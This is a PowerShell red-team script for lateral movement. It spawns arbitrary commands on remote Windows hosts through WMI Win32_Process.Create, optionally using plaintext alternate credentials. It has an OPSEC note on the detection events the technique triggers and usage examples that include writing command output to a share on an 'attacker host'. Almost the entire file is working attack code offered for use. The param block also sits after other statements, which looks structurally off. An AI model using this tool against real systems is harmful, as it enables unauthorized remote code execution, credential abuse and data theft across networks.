#Requires -Version 5.1
# ATT&CK: T1047 - Windows Management Instrumentation
# OPSEC: Triggers 4104 (ScriptBlock logging), 4688 (wmic.exe or WMI activity), 4624 (logon event
#        on target). WMI lateral movement generates event 4648 (explicit credential logon) on the
#        initiating host and Sysmon event 20 (WMI activity) on the target if Sysmon is deployed.
#        Command output is NOT returned inline — see -OutFile or poll a dropped file.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][string]$Target,
    [Parameter(Mandatory)][string]$Command,
    [string]$User      = "",
    [string]$Password  = "",
    [string]$OutFile   = "",
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    Remote command execution via WMI Win32_Process. No PSRemoting or external tools required.

.DESCRIPTION
    Uses Win32_Process.Create() over WMI to spawn a process on a remote host. Equivalent to
    'wmic /node: process call create' but fully PowerShell-native. Supports alternate credentials.
    WMI exec is fire-and-forget — the process is spawned but output is not captured inline.
    To retrieve output, redirect to a file share or UNC path accessible from the attacker host.

.PARAMETER Target
    Remote hostname or IP address.

.PARAMETER Command
    Full command line to execute on the remote host (runs as SYSTEM context via WMI service).

.PARAMETER User
    Username for alternate credentials (e.g. DOMAIN\user or .\localadmin). If omitted, uses
    current session credentials.

.PARAMETER Password
    Plaintext password for alternate credentials. Required if -User is specified.

.PARAMETER OutFile
    Local file to append execution log (target, command, PID returned by WMI, timestamp).

.EXAMPLE
    # Run as current user
    .\wmi_exec.ps1 -Target 192.168.1.20 -Command "cmd.exe /c whoami > C:\Windows\Temp\out.txt"

    # Alternate credentials
    .\wmi_exec.ps1 -Target 192.168.1.20 -Command "cmd.exe /c ipconfig" -User CORP\admin -Password "P@ssw0rd"

    # Retrieve output via UNC share (attacker must host the share)
    .\wmi_exec.ps1 -Target 192.168.1.20 -Command "cmd.exe /c whoami >> \\192.168.1.10\share\out.txt"
#>

Write-Host "[*] WMI exec → $Target" -ForegroundColor Cyan
Write-Host "    Command: $Command" -ForegroundColor White

try {
    $wmiArgs = @{
        Class       = "Win32_Process"
        Name        = "Create"
        ArgumentList = $Command
        ComputerName = $Target
        ErrorAction  = "Stop"
    }

    if ($User -ne "") {
        $secPwd    = ConvertTo-SecureString $Password -AsPlainText -Force
        $cred      = New-Object System.Management.Automation.PSCredential($User, $secPwd)
        $wmiArgs["Credential"] = $cred
    }

    $result = Invoke-WmiMethod @wmiArgs

    if ($result.ReturnValue -eq 0) {
        Write-Host "[+] Process spawned. PID: $($result.ProcessId)" -ForegroundColor Green
        $logLine = "[$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')] $Target | PID=$($result.ProcessId) | $Command"
        if ($OutFile -ne "") { $logLine | Out-File -FilePath $OutFile -Append -Encoding utf8 }
    } else {
        $errMap = @{
            2  = "Access denied"
            3  = "Insufficient privilege"
            8  = "Unknown failure"
            9  = "Path not found"
            21 = "Invalid parameter"
        }
        $msg = if ($errMap.ContainsKey($result.ReturnValue)) { $errMap[$result.ReturnValue] } else { "Return code $($result.ReturnValue)" }
        Write-Host "[-] WMI call failed: $msg" -ForegroundColor Red
    }
} catch {
    Write-Host "[-] Error: $($_.Exception.Message)" -ForegroundColor Red
    exit 1
}
